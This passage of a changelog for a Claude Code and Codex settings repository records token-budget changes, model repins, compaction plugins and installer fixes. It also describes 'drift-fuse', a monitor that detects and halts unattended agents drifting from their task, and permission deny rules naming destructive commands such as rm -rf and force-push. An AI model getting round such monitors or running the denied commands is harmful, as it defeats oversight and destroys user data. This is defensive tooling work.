- `tester` agent defaults to E2E tests that save an artifact, and drops unit-test-first guidance and line-coverage targets.
- `plan-ceo-review` test review checks for E2E coverage and artifacts instead of a unit-heavy test pyramid.
- `plan-feature` defaults its testing requirement to E2E tests with artifacts instead of unit and integration tests.
- AGENTS.md drops four lines that repeated other sections, to stay under its 16 KiB always-loaded budget.

**Removed:**
- Four low-signal test blocks: the `platform` checks in `lib-helpers.test.ts`, two schema restatements in `setup.test.ts`, and a passthrough check in `status.test.ts`. An audit of all 92 test files found the rest guard real hook, permission, redaction, and regression behavior.

**Fixed:**
- README and docs index links pointed at a `CLAUDE.md` that no longer exists; they point at `CLAUDE-FULL.md`.

## [15.31.0] — 2026-09-23

Cut the fixed context every session starts with, and add a way to measure token spend.

**Changed:**
- `ENABLE_TOOL_SEARCH` is `auto:2` (was `auto:10`). The threshold is a share of the context window, so on 1M-window models 10% (100K) never triggered and every MCP and deferrable built-in tool schema loaded on every request. A fresh session measures 34.8K tokens in `/context` instead of 85.8K. MCP tools, context7 included when its server entry lacks `alwaysLoad`, now cost one tool search on first use.
- This repo's `.claude/settings.json` excludes its root `AGENTS.md`, which loaded a second time next to the installed copy the user `CLAUDE.md` imports (5.9K tokens per request in cc-settings sessions).

**Added:**
- `bun run tokens` (`src/scripts/token-report.ts`, `src/lib/token-usage.ts`): API-equivalent cost from Claude Code transcripts, deduped per request, split by billing type (input, 5m and 1h cache writes, cache reads, output), main session vs subagents, subagent type, and model, with each thread's cold prefix. Managed-files manifest version 12 and Codex runtime manifest version 10 install both files, so existing installs on either host upgrade cleanly.

**Measured, no change:**
- Main-conversation cache TTL stays `1h`. Replaying 30 days of transcripts (18K requests) under a 5-minute TTL costs 57% more: 844 gaps of 5 to 60 minutes would each re-write a ~200K prefix.
- Delegation guidance stays. Subagents were 16% of 30-day spend. The named agents start from 11-20K-token prefixes and cost $0.10-3.27 per spawn; the 170K-prefix outliers are built-in `general-purpose` spawns and forks, which the MCP deferral above also shrinks.

**Files changed:**
- config/10-core.json
- .claude/settings.json
- .claude/AGENTS.md
- docs/settings-reference.md
- src/scripts/token-report.ts
- src/lib/token-usage.ts
- src/lib/install-source-inventory.ts
- src/lib/claude-managed-file-manifests.ts
- src/lib/codex-runtime-manifests.ts
- tests/token-usage.test.ts
- tests/install-e2e.test.ts
- tests/codex-install.test.ts
- package.json

## [15.30.1] — 2026-09-23

Run the one cross-model Codex review on direct pushes too, so repos that push straight to main without a PR (like this one) still get a Codex pass.

**Changed:**
- `codex-verify` hook policy: in a repo with no PR, run the single review before each push with `review --base origin/<branch>`, so it covers the unpushed commits rather than only uncommitted changes. Still one review per change, not per turn.
- `CLAUDE-FULL.md`, `skills/codex/SKILL.md`, `docs/codex-bridge.md`, `README.md`: state the same trigger.

**Files changed:**
- src/hooks/codex-verify.ts
- CLAUDE-FULL.md
- skills/codex/SKILL.md
- docs/codex-bridge.md
- README.md

## [15.30.0] — 2026-09-22

Add a "No Loose Ends" guardrail to the portable standards, so Claude Code and Codex finish the follow-ups their own changes create instead of listing them.

**Added:**
- `AGENTS.md` "No Loose Ends": after a delete, rename, or move, find and fix every reference in the same pass, including sibling checkouts the files point to. A follow-up that takes minutes gets done, not suggested. Only decisions, missing access, or changes outside the task's repositories go back to the user.

**Removed:**
- The Tech Stack copy of "check the latest version before installing", which repeated External Libraries step 2. This keeps `AGENTS.md` under its 16 KiB ceiling.

**Files changed:**
- AGENTS.md

## [15.29.2] — 2026-09-22

Docs-only: decision records for two evaluations that ended in no-go.

**Added:**
- `docs/audits/gortex-2026-09-21.md`: Gortex v0.64.4 misses a renamed cross-file TypeScript caller that native-ts finds, so native-ts stays the code-intel default.
- `docs/audits/skill-routing-2026-09-21.md`: Laya MLX and two Jev formulations fail the recall, false-suggestion, and latency gates for suggesting skills, so both hosts keep their own skill selection.

**Files changed:**
- docs/audits/gortex-2026-09-21.md
- docs/audits/skill-routing-2026-09-21.md

## [15.29.1] — 2026-09-22

Docs-only: `docs/codex.md` catches up with the current models and explains why adaptive effort stays off.

**Changed:**
- Execution roles are documented as running on `gpt-6-sol`, and the Claude bridge as defaulting to Opus 5.5.
- New "Adaptive reasoning effort" section: cc-settings does not enable Jev-driven effort changes for Astra or Fable, because neither host has a verified integration that preserves the prompt cache.

**Files changed:**
- docs/codex.md

## [15.29.0] — 2026-09-22

Move Codex execution work to the GPT-6 generation now that Codex CLI 0.156.0 lists `gpt-6-sol` and `gpt-6-luna`.

**Changed:**
- `codex-run.ts exec` defaults to `gpt-6-sol` instead of `gpt-5.6-sol`, which Codex now labels an older model. `review` and `ask` stay on `gpt-6-astra`. `CODEX_EXEC_MODEL` and `--model` still override.
- Native Codex agents on the `sonnet` tier (`implementer`, `tester`, `explore`, `scaffolder`, `deslopper`, `reviewer`, `claude-verifier`) get `model = "gpt-6-sol"`. The `haiku` tier maps to `gpt-6-luna`; no shipped agent uses it today.

**Files changed:**
- `src/lib/codex.ts`
- `src/lib/codex-install-state.ts`
- `src/scripts/codex-run.ts`
- `skills/codex/SKILL.md`
- `docs/agent-models.md`
- `docs/codex-bridge.md`
- `tests/codex.test.ts`
- `tests/codex-install.test.ts`
- `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`, `src/setup.ts`

## [15.28.0] — 2026-09-22

Tune the instruction files for Opus 5.5 and Fable 5.1, following Anthropic's prompt-audit guidance for those models.

**Changed:**
- The clarifying round now fires only when a request's readings would lead to materially different work, not whenever a task crosses the delegation bar. Size alone no longer triggers questions; the agent makes routine calls and states its assumption. Updated in `AGENTS.md`, `CLAUDE-FULL.md`, `output-styles/darkroom.md`, `codex/AGENTS.append.md`, the `delegation-detector` hook message, and the `refactor` skill.
- `AGENTS.md` drops the blanket "These rules are non-negotiable." line and the all-caps NEVER/MUST/Mandatory markers. Current models over-apply pressure language; each rule already states its reason.
- Redundant instructions removed, measured against v15.27.0: Claude's always-loaded files drop from 33,572 to 31,859 bytes, Codex's portable file from 16,313 to 16,066. `CLAUDE-FULL.md` loses its copies of the register rules and "Numbers" (subagents already get both through the `AGENTS.md` import); the two register lines only it had (mannered prose, when structure helps) move into `AGENTS.md`, so Codex gets them too. `AGENTS.md` loses "Philosophy", "Getting Started", "Autonomous Execution" (current models read and search without asking; destructive-action confirmation stays under Safety), and a third copy of the React Compiler rule.
- `.claude/AGENTS.md` states the runtime and dependencies in present tense and points to the "Skill library ratchets" section instead of a soft cap that no longer exists.

**Files changed:**
- AGENTS.md
- CLAUDE-FULL.md
- output-styles/darkroom.md
- codex/AGENTS.append.md
- src/hooks/delegation-detector.ts
- skills/refactor/SKILL.md
- .claude/AGENTS.md
- package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json, src/setup.ts, CHANGELOG.md

## [15.27.0] — 2026-09-22

Sync with Claude Code v2.1.280 and Codex 0.156.0. The judgment agents and the Codex-to-Claude bridge now run on Claude Opus 5.5.

**Adopted:**

- **Claude Opus 5.5 for judgment work** (Claude Code 2.1.280). `maestro`, `planner` and `security-reviewer`, the six profiles, and the `claude-run.ts` / `claude-verifier` default move from `claude-opus-5` to `claude-opus-5-5`. Opus 5.5 is the new default Opus and costs less per token ($4/$20 per Mtok against $5/$25, cache reads $0.20 against $0.50). Without the repin those agents would have stayed on the older, pricier model while `/model opus` moved on. The Codex tier map adds `claude-opus-5-5` → `gpt-6-astra` and keeps `claude-opus-5` for anyone still pinning it.
- **`CLAUDE_CODE_MAX_MCP_DESCRIPTION_LENGTH` documented** (2.1.280). It changes the 2,048-character cap on MCP tool descriptions and server instructions. cc-settings leaves it unset, because a higher cap spends context on every session.

**Docs:** `docs/agent-models.md` cost comparison now reads Fable at 2.5x Opus 5.5 on base tokens. The cache-read argument for escalating to Fable is weaker: Fable's $0.25 re-reads now cost about the same as Opus 5.5's $0.20, not less.

**Unchanged pending evidence:** the long-context-premium line in `CLAUDE-FULL.md` and `MANUAL.md` (current API docs confirm no premium only for Opus 4.7 and 4.8), the advisor pairing table, and the handoff degradation thresholds (no Opus 5.5 data yet).

**Skipped:** 2.1.279's server-side auto-mode classifier default (documented in 15.26.1); dialog keys, fullscreen mouse, `/permissions` and `/config` UI; per-model effort changes (`CLAUDE_CODE_EFFORT_LEVEL` still sets the default); the `PermissionRequest` agent-hook refusal and the `~/.claude/skills` manifest trash fix (nothing here wires either). Codex 0.156.0 is UI-only for cc-settings: `/tui`, voice, `/usage`, themes, `/daemon`, command-center worktree sessions, and the `personality` deprecation touch no installed surface.

**Files changed:**
agents/maestro.md
agents/planner.md
agents/security-reviewer.md
profiles/maestro.md
profiles/nextjs.md
profiles/react-native.md
profiles/react-router.md
profiles/tauri.md
profiles/webgl.md
src/lib/claude-bridge.ts
src/lib/codex-install-state.ts
src/scripts/claude-run.ts
tests/claude-bridge.test.ts
CLAUDE-FULL.md
codex/AGENTS.append.md
codex/agents/claude-verifier.md
docs/agent-models.md
docs/claude-vs-codex.md
docs/codex-bridge.md
docs/frontmatter-reference.md
docs/profiles.md
docs/settings-reference.md
upstream/claude-code-manifest.json
upstream/codex-manifest.json
package.json
.claude-plugin/plugin.json
.codex-plugin/plugin.json
src/setup.ts

## [15.26.1] — 2026-09-21

Sync with Claude Code v2.1.278. Docs only; Codex stays at 0.155.1.

- **`CLAUDE_CODE_AUTO_MODE_SERVER` now documents the 2.1.278 default.** Auto mode runs its permission classifier server-side by default for Claude API, Enterprise, Bedrock, Vertex, Foundry and gateway sessions, with no classifier overhead billed and a warning when it falls back to the billed local classifier; `"0"` opts out on the non-first-party platforms. The row in `docs/settings-reference.md` had described the pre-2.1.278 opt-in.
- Skipped: the `Auto mode server` row in `/status` (native UI, nothing in cc-settings mirrors it).
- Files changed: `docs/settings-reference.md`, `upstream/claude-code-manifest.json`, four version sites.

## [15.26.0] — 2026-09-19

- **`drift-fuse` plugin** (`plugins/drift-fuse/`, `drift-fuse@cc-settings`, enabled by `config/10-core.json` and installed by `setup.sh`). Watches an unattended run for drift from the task the person asked for. `prompt.submit` keeps the person's prompts (`composer` or `bridge` origin) as the task contract: one long enough to name a task replaces it, a short one or a slash command is appended (`then: fix billing`), pasted tool output changes nothing; the contract is snapshotted per turn, and a turn whose contract a person replaced mid-turn is not scored (both from the Codex review); `tool.call` records the main loop's edits, writes and Bash command heads; `turn.complete` sends the contract, those actions and the head of the answer to TypeSafe's Jev model with one `noul` question (did this turn serve the task) through `$.http.fetch`, 2.5 s timeout via `$.clock.sleep`. A turn under `driftBelow` (0.35) is a strike; `tripAfter` (2) consecutive strikes trip the fuse. A tripped fuse redirects the next prompt no person typed (a loop wakeup, a routine, a task notification, an SDK turn) by attaching one context line that names the task and the last turn's actions, or drops it when `onTrip` is `pause`; a person's prompt always passes and resets the contract and the fuse. By default only turns started by a non-person prompt are scored (`scope: "unattended"`); `scope: "all"` scores every main-loop turn. Without a `TYPESAFE_API_KEY`, or on any Jev failure, nothing is scored. The contract prompt, file paths, command heads and answer head leave the machine for each scored turn. Pure decision functions (`foldTurn`, `describeToolCall`, `scoringState`, `redirectLine`) and the hook wiring are covered by `tests/drift-fuse.test.ts` under `bun test`; `claude plugin validate` passes.
- **The auto-update agent no longer posts a desktop notification when it skips because cc-settings has uncommitted or staged changes.** That skip is the developer's own work in progress, and the launch agent runs daily, so the toast repeated every morning; an `osascript` notification also has no click target, so clicking it opened Finder. The skip is still logged and recorded in the last-run state; blocked checkouts, clone failures and setup failures still notify. Reaches an existing install on the next `bash setup.sh`. Separately, every full `bun test` run posted one real "origin is not the expected repo" toast: the blocked-origin case in `tests/auto-update-script.test.ts` sets `NODE_ENV=production` to prove the test-only git override is ignored outside tests, which also unmuted the notifier; the test now sets `CI=true` as well, the notifier's other mute.
- Files changed: `plugins/drift-fuse/**`, `.claude-plugin/marketplace.json`, `config/10-core.json`, `src/lib/claude-install-settings.ts`, `src/lib/install-lifecycle.ts`, `src/lib/install-display.ts`, `src/scripts/auto-update.ts`, `package.json` (`typecheck:plugins`), `tsconfig.json`, `tests/drift-fuse.test.ts`, `tests/plugin-manifest.test.ts`, `tests/auto-update-script.test.ts`, `docs/hooks-reference.md`, four version sites.

## [15.25.0] — 2026-09-18

First cc-settings plugin built on the pattern of Claude Code's own built-in mods (`anthropics/claude-code/mods`), and a quieter compaction transcript.

- **`context-report` plugin** (`plugins/context-report/`, `context-report@cc-settings`, enabled by `config/10-core.json` and installed by `setup.sh`). Hooks `prompt.context` and reports the `instructionFiles` the engine actually put behind the `claudeMd` block, once per context load: `Instructions loaded (6 files, 79.5 KB): user ~/.claude/CLAUDE.md +@AGENTS.md · project ./AGENTS.md ./.claude/AGENTS.md · memory 1`. It reads the chain's result, not its input, because the built-in `agents-md` mod is seated beneath it and adds a project's `AGENTS.md` inside `next()`; the first live run reported 3 files for that reason and 6 after the fix. Two hints ride on the same facts: a project-tier `CLAUDE.md` or `CLAUDE.local.md` that keeps the project's `AGENTS.md` from loading (names `/cc migrate`, rename or merge by whether an `AGENTS.md` exists on disk via `$.fs.stat`), and a user `CLAUDE.md` without the `@AGENTS.md` import. Headless sessions log to the debug sink. The classic SessionStart banner's `Standards:` line and the 15.24.0 migration hint in `src/lib/project-awareness.ts` are gone; they guessed from the filesystem and could not see imports or the native read. The live check also surfaced a stray `~/AGENTS.md` (a 27 KB Codex-only file from an earlier install) loading as a project file in every session under home.
- **`compaction-trigger` 0.3.0** hooks `ui.log` and rewrites fast-jev-compaction's per-item `decisions:` dump to the debug log (`next({ ...e, to: "debug" })`); the `kept N/M messages` summary still shows. Upstream has no option for this and is outside darkroomengineering, so the override lives here. The Jev plugin itself stays external and pinned: it is actively maintained, and folding its 1,270 lines in would mean owning the transcript-rewriting code.
- **Shared plugin types.** `plugins/types/claude-code.d.ts` (regenerated from 2.1.277; `claude -p '/plugin-types <dir>'` works headless) replaces the per-plugin copy; both tsconfigs include it, `bun run typecheck:plugins` checks both plugins. `bunfig.toml` pins `bun test` to `tests/` so each plugin's `tests/` folder can hold `claude-code/testing` kit tests for `claude plugin test`, which the 2.1.277 public build does not ship yet; `bun test` covers the pure `report()` and `isDecisionDump()`.

**Files changed:**
- `plugins/context-report/{.claude-plugin/plugin.json,hooks/hooks.json,hooks/register.ts,tests/register.test.ts,tsconfig.json}`
- `plugins/types/claude-code.d.ts` (moved from `plugins/compaction-trigger/types/`), `plugins/compaction-trigger/{hooks/trigger.ts,tsconfig.json,.claude-plugin/plugin.json}`
- `.claude-plugin/marketplace.json`, `config/10-core.json`, `src/lib/{claude-install-settings,install-display,install-lifecycle,project-awareness}.ts`
- `bunfig.toml`, `tsconfig.json`, `package.json`
- `tests/{context-report,compaction-trigger,plugin-manifest}.test.ts`
- `docs/hooks-reference.md`, `src/setup.ts`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`, `CHANGELOG.md`

## [15.24.0] — 2026-09-18

Sync with Claude Code v2.1.277 and Codex v0.155.1, and move the standards file onto the path Claude Code now reads.

**AGENTS.md is now the file, not a pointer.** Claude Code 2.1.277 reads a project's `AGENTS.md` as project instructions whenever the project has no `CLAUDE.md` (built-in `agents-md` mod; `/config` → Project instructions; `pluginConfigs["agents-md@builtin"].options.instructionFiles`). It has no user-level fallback, so `~/.claude/CLAUDE.md` stays, but it now `@`-imports `AGENTS.md` instead of asking the model to read it, which the upstream docs single out as the pattern to replace: the ~4K-token standards file loads every turn, in subagents too, where before it loaded only when the model chose to open it. The repo's own `CLAUDE.md` moved to `.claude/AGENTS.md` (root `AGENTS.md` is an installed artifact), `.claude/` is un-ignored so that file, `.claude/settings.json`, and the pre-commit hook are tracked, the SessionStart banner prints a hint when a project still has a `CLAUDE.md`, `.claude/CLAUDE.md`, or `CLAUDE.local.md`, and `/cc migrate` renames or merges it after showing the plan. `whats-on` now checks the installed `CLAUDE.md` for the import and reports the truth either way.

**Adopted:**
- `syncClaudeAiSkills` / `syncClaudeAiPlugins` (2.1.275) in `src/schemas/settings.ts`, the manifest, and `docs/settings-reference.md`: `false` keeps a machine off the claude.ai account sync. Not set; per-user.
- `CLAUDE_CODE_MCP_STARTUP_WAIT_MS` and `OTEL_LOG_MANAGED_SETTINGS` (2.1.274) tracked in the manifest and env table, with the `MCP_SDK_GENERATION` / `MCP_PROTOCOL_NEGOTIATION` opt-outs now that the v2 MCP client is the default on every install (2.1.274). The startup-wait knob matters for `claude -p` scripts whose first turn must not block on a slow server.
- `enabledPlugins` and `pluginConfigs` added to the manifest's `knownSettingsKeys`; the schema has declared them since 15.x and the scanner flagged the gap.
- `docs/settings-reference.md` gains the Project instructions section (modes, what does and does not count as a `CLAUDE.md`, nested `AGENTS.md` on `Read`, `claudeMdExcludes` applying, where support is absent), the `/update-config` `Edit(path)` note (2.1.275), and the `sandbox.excludedCommands` every-part rule (2.1.277). `docs/hooks-reference.md` notes `/plugin install --marketplace` (2.1.275). `CLAUDE-FULL.md` says subagent results arrive under a marked, indented header (2.1.277). `docs/codex.md` notes Codex 0.155.1 leaves reasoning summaries off by default.

**Deletions / Native-now-redundant:**
- `taskOutputMaxChars` (schema, manifest, docs) and the `TaskOutput` tool (manifest `knownBuiltinTools`): 2.1.277 removed the tool, Claude reads a background task's output file with Read, and `TASK_MAX_OUTPUT_LENGTH` is inert. `bashOutputMaxChars` stays.

**Skipped:** Claude apps gateway items, `"type": "sdk"` MCP entries (never in our schema), `/code-review` inline prompts, VSCode, web, Claude Tag, Code Review, Windows, Bedrock/Vertex/Foundry; on the Codex side `/voice`, Touch ID for MCP, the agents overview, daemon update schedules, Bedrock credentials, memory v2, and Guardian internals touch no installer surface.

**Follow-up, not started:** `anthropics/claude-code/mods/` publishes the four built-in plugins as function-hook modules (`register(on, options)` on engine events such as `prompt.context` and `session.start`, tested with `claude plugin test`). cc-settings' SessionStart scripts and the statusline could become one such mod and read the instruction files the engine actually loaded instead of inferring them.

**Files changed:**
- `.claude/AGENTS.md` (was `CLAUDE.md`), `.claude/settings.json`, `.claude/hooks/pre-commit-invariants.ts`, `.gitignore`
- `CLAUDE-FULL.md`, `MANUAL.md`, `docs/settings-reference.md`, `docs/hooks-reference.md`, `docs/codex.md`, `docs/whats-on.md`
- `skills/cc/SKILL.md`
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `src/lib/project-awareness.ts`, `src/scripts/whats-on.ts`, `tests/whats-on.test.ts`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `src/setup.ts`, `package.json`, `.claude-plugin/plugin.json`, `.codex-plugin/plugin.json`, `CHANGELOG.md`

## [15.23.0] — 2026-09-18

- **The delegation detector asks Jev instead of matching regexes, when a TypeSafe key is set.** `src/hooks/delegation-detector.ts` sends the incoming prompt to TypeSafe's Jev model with one statement (would this touch 3+ files, need 12+ tool calls, or run several workstreams) and fires the advisory at probability ≥ 0.7. Measured on 1,102 real prompts from this machine's transcripts, judged against what the turn actually did (3+ files or 12+ tool calls): the regex fired 21 times with 10 correct; Jev at 0.7 fired 83 times with 53 correct. Latency p50 321 ms, p95 419 ms, under the hook's 3 s timeout; the whole replay cost $0.018. The prompt text leaves the machine for this call, which makes this the only cc-settings hook that sends prompt text anywhere; without a key, or on any failure or 2 s timeout, the regex score decides exactly as before. Recall stays low at every threshold because most big turns start from prompts that read small, so this is a better detector, not a complete one.
- `src/lib/jev.ts` is a small shared client (`typesafeKey()`, `jevNoul()`): key from the process env or the settings `env` block, one `noul` question, null on any failure. `TYPESAFE_ENDPOINT` overrides the API URL for tests.
- The delegation "fired" telemetry line gains an optional `jev` probability next to the integer `score`; still no prompt text.
- Managed-file manifests bump (Claude 10 → 11, Codex runtime 8 → 9) so `src/lib/jev.ts` reaches existing installs on the next `setup.sh`; earlier versions keep reporting exactly the files they own.
- Files changed: `src/hooks/delegation-detector.ts`, `src/lib/jev.ts`, `src/lib/escalate-telemetry.ts`, `src/lib/install-source-inventory.ts`, `src/lib/claude-managed-file-manifests.ts`, `src/lib/codex-runtime-manifests.ts`, `tests/install-e2e.test.ts`, `tests/delegation-detector.test.ts`, `docs/hooks-reference.md`, four version sites.

## [15.22.2] — 2026-09-18

- **`/qa` and `/lighthouse` work with `chrome-devtools` or `aside-devtools`, and no longer warn when neither is registered.** Both names run the same package, so the skills list both tool prefixes in `allowed-tools` and tell the model to use whichever is present. Without either, `/qa` reviews the code and asks for a screenshot; `/lighthouse` runs the CLI loop without screenshots. The installer's "missing MCP: chrome-devtools" warning for these two skills is gone.
- **Skill prerequisites can be any-of and optional.** `requires: - mcp:` takes a list of names, satisfied by any one registered server, and `optional: true` marks a prerequisite the installer never warns about (`src/schemas/skill.ts`, `src/lib/skill-prereqs.ts`). Documented in `docs/skill-authoring.md`.
- Files changed: `src/schemas/skill.ts`, `schemas/skill.schema.json`, `src/lib/skill-prereqs.ts`, `tests/skill-prereqs.test.ts`, `skills/qa/SKILL.md`, `skills/lighthouse/SKILL.md`, `docs/skill-authoring.md`, four version sites.

## [15.22.1] — 2026-09-18

- **A DevTools MCP server you already run under another name no longer gets a second copy from cc-settings.** The Aside browser registers `aside-devtools`, which runs `chrome-devtools-mcp`, the package cc-settings ships as `chrome-devtools`. Both loaded meant every DevTools tool schema twice per turn, and deleting ours by hand lasted one install because the merge re-added any team entry `~/.claude.json` lacked. The installer now compares the npm package behind `bunx`/`npx` entries and skips a team server whose package a differently named user entry already runs (`duplicateTeamServers` in `src/lib/mcp.ts`). A user entry that only shares the name is still handled by the existing shadowing rule. `/qa` and `/lighthouse` note that the `mcp__<name>__` prefix follows the registered server name.
- Files changed: `src/lib/mcp.ts`, `tests/mcp.test.ts`, `skills/qa/SKILL.md`, `skills/lighthouse/SKILL.md`, four version sites.

## [15.22.0] — 2026-09-18

- `ENABLE_TOOL_SEARCH` drops from `auto:50` to `auto:10`, so MCP tool schemas defer instead of riding along on every turn. On a 1M-window model the 50% threshold never triggered. Measured in one Fable session: the fixed context floor was ~121K tokens (cache-read prefix on the first turn after compaction) and the first turn after every compaction already sat at 146K to 148K, so the 150K compaction trigger left 46K to 80K of real conversation per window and compaction ran five times in 48 minutes. The floor after this change is not yet measured; check the first-turn `cache_creation_input_tokens` on a fresh session.
- The `compaction-trigger` plugin (0.2.0) copies `TYPESAFE_API_KEY` from the settings `env` block into the process env before each compaction request. The verbatim plugin reads the env first, so a session started before a key rotation kept sending the old key: three of that session's five compactions fell back to the built-in summary on a 401 and took 67 to 70 seconds each instead of 1.2 to 1.4 seconds. Whether `$.env.set` in one plugin is visible to another plugin's `$.env.get` in the same session is not yet verified live; the fallback path is unchanged if it is not.
- The compaction threshold itself stays at 150K. Widening it was considered and rejected: on Opus and Sonnet it would cross the 200K long-context line, and both compaction paths rewrite everything after the fixed prefix, so fewer, later compactions cost more per turn without saving cache writes.

**Files changed:** config/10-core.json, plugins/compaction-trigger/hooks/trigger.ts, plugins/compaction-trigger/.claude-plugin/plugin.json, tests/compaction-trigger.test.ts, src/scripts/session-start.ts, docs/settings-reference.md, docs/hooks-reference.md, src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json, CHANGELOG.md

## [15.21.3] — 2026-09-18

- A TypeSafe key supplied to the installer (`--typesafe-key=<key>` or the prompt) is now also written as `TYPESAFE_API_KEY` into the settings `env` block. Since 15.21.0 it went only into the plugin's sensitive `apiKey` option, which nothing but the compaction plugin can read, so the session banner kept reporting native compaction and no hook or script could use Jev. Later installs keep the value (the env merge is user-wins). Re-run `setup.sh --typesafe-key=<key>` to write it on an existing install.

**Files changed:** src/lib/claude-install-settings.ts, src/lib/install-display.ts, tests/typesafe-key-persist.test.ts, docs/install.md, docs/hooks-reference.md, src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json, CHANGELOG.md

## [15.21.2] — 2026-09-18

- Hook `if` filters now live on each hook action instead of the matcher group. Claude Code only evaluates `if` on the action object, so the group-level filters on the pre-commit, pre-PR, pre-push, and package-install hooks were never applied (the scripts self-gate, so behavior was unchanged, but each spawned on every Bash call). Worse, `claude plugin marketplace add` and `claude plugin install` rewrite settings.json without the unknown group key, which the installer runs after fingerprinting the hooks block, so every session since 15.21.0 started with a hooks-fingerprint mismatch warning. Reproduced on Claude Code 2.1.276 with an isolated `CLAUDE_CONFIG_DIR`. Re-run `setup.sh` to clear the warning.

**Files changed:** config/40-hooks.json, src/schemas/hooks.ts, src/scripts/pre-commit-tsc.ts, docs/hooks-reference.md, src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json, CHANGELOG.md

## [15.21.1] — 2026-09-18

- The TypeSafe key prompt now hides input. The 15.21.0 prompt let readline run the terminal in its own raw mode, where readline echoes keystrokes itself and `stty -echo` has no effect, so the key appeared on screen. The prompt now reads a plain line with echo off; Ctrl+C still skips.
- The installer runs `claude plugin marketplace update cc-settings` before installing, so a plugin added in the same release is visible; `marketplace add` alone does not refresh an existing registration, which is why 15.21.0 could not install `compaction-trigger` on upgrade.

**Files changed:** src/lib/prompts.ts, src/lib/claude-install-settings.ts, src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json, CHANGELOG.md

## [15.21.0] — 2026-09-18

Long sessions can now compact without losing their text. cc-settings adopts [fast-jev-compaction](https://github.com/tamaratran/fast-jev-compaction), a Claude Code function-hooks plugin that, at compaction time, asks TypeSafe's Jev model which tool calls and results are still needed and removes only those, keeping every user and assistant message verbatim. Native compaction is a summary; this keeps file paths, error text, and decisions intact.

- **Function hooks enabled.** `CLAUDE_CODE_ENABLE_FUNCTION_HOOKS=1` in the composed env (early access, Claude Code 2.1.274+). `docs/hooks-reference.md` gains a "Function hooks (early access)" section with a plain-language explainer of Jev and the compaction, its cost (input $0.042 per million tokens, output free), and its limits.
- **Upstream pinned, trigger replaced.** Settings declare the `fast-jev-compaction` marketplace pinned to commit `e3f262a` and enable the plugin with its own percentage trigger disabled (`compactAtPercent: 100`). A new cc-settings plugin, `plugins/compaction-trigger`, requests compaction from `turn.complete` when `context.tokens` passes 150,000 (configurable, with a 3-turn backoff), so compaction tracks the 200K working ceiling instead of 60% of a 1M window, which on a 200K model would have summarized every 30K tokens.
- **Installer.** The full profile registers both marketplaces and installs both plugins through the `claude` CLI, fail-open, skipped for the light profile, under `CC_SETTINGS_SKIP_PLUGIN_INSTALL=1`, or whenever HOME resolves inside the OS temp directory, which is how every test sandbox looks, so no test can reach the real plugin store or the network. An interactive install prompts once for a TypeSafe key with input hidden; `--typesafe-key=<key>` supplies it non-interactively. The key is stored through the plugin's sensitive `apiKey` option in Claude Code's secure storage, never in a managed file, and is redacted from every printed line. Without a key the install says so and compaction stays native.
- **Settings schema** declares `enabledPlugins` and `pluginConfigs`; the SessionStart banner reports whether verbatim compaction is active; the uninstall summary names the plugins and the removal command.

- **Key prompt.** Input is hidden through `stty -echo` around a standard readline question, and Ctrl+C or Enter skips the key instead of aborting the install (the first raw-mode version hung under Bun and a Ctrl+C there left a half-copied install that both reinstall and rollback refused; restoring the drifted files from the run's backup tarball clears that state). The plugin summary line names only the plugins that actually installed. The `compaction-trigger` install needs this release on GitHub main first, because the `cc-settings` marketplace is fetched from there; on the machine that publishes a release, run `claude plugin marketplace update cc-settings && claude plugin install compaction-trigger@cc-settings` after the push.

**Files changed:**
- plugins/compaction-trigger/ (new: manifest, hooks/trigger.ts, types, tsconfig), tests/compaction-trigger.test.ts, tests/plugin-key-redaction.test.ts (new)
- .claude-plugin/marketplace.json, config/10-core.json, src/schemas/settings.ts, schemas/settings.schema.json
- src/setup.ts, src/lib/install-types.ts, src/lib/claude-install-settings.ts, src/lib/install-display.ts, src/lib/install-lifecycle.ts, src/lib/prompts.ts, src/scripts/session-start.ts, setup.sh, setup.ps1
- tests/install-e2e.test.ts, tests/settings-merge.test.ts, tests/plugin-manifest.test.ts, tests/setup-args.test.ts
- README.md, docs/hooks-reference.md, docs/install.md, docs/settings-reference.md, docs/cache-strategy.md, CLAUDE-FULL.md
- package.json, tsconfig.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.20.0] — 2026-09-17

Two follow-ups from the usage-insights report, plus the repair they immediately paid for.

- **`git branch -D` and `git stash drop` ask instead of deny.** Both are reflog-recoverable for about 90 days, and they were the two most frequent mid-session interruptions. `config/30-permissions.json` moves them (and `git branch -d -f`) from `deny` to a new `ask` list, and `safety-net.ts` no longer hard-blocks them; `git stash clear`, force-push, the DELETE API rules, and the `rm -rf` set stay denied. SECURITY.md and the settings reference say why.
- **Repo-local pre-commit invariants.** `.claude/settings.json` in this repository wires `.claude/hooks/pre-commit-invariants.ts`, a PreToolUse hook that runs the fast invariant tests (prompt byte ceilings, skill/agent/profile lints, manifests, schemas, docs sync, version drift) before every `git commit` and blocks on failure. It is not installed anywhere; it guards this repo's own main branch, which takes direct pushes. The full suite still runs before a PR.
- **Prompt budgets restored.** The first dry run of that hook found that 15.18.0 and 15.19.0 had pushed `AGENTS.md` and the output style past their byte ceilings. Both are trimmed back under budget: the AGENTS.md knowledge sections are merged into one, examples that the docs already carry are gone, and the four newest guardrails are tightened without losing a rule.

**Files changed:**
- .claude/settings.json, .claude/hooks/pre-commit-invariants.ts (new)
- config/30-permissions.json, src/hooks/safety-net.ts, tests/safety-net.test.ts
- AGENTS.md, output-styles/darkroom.md, SECURITY.md, docs/settings-reference.md, CLAUDE.md
- src/setup.ts, package.json, .claude-plugin/plugin.json, .codex-plugin/plugin.json
- CHANGELOG.md

## [15.19.0] — 2026-09-17

Six guidance changes from the 2026-09-17 usage-insights report, which found that most interruptions were permission denials, and that two failed sessions were OS-level blockers no iteration rule caught.

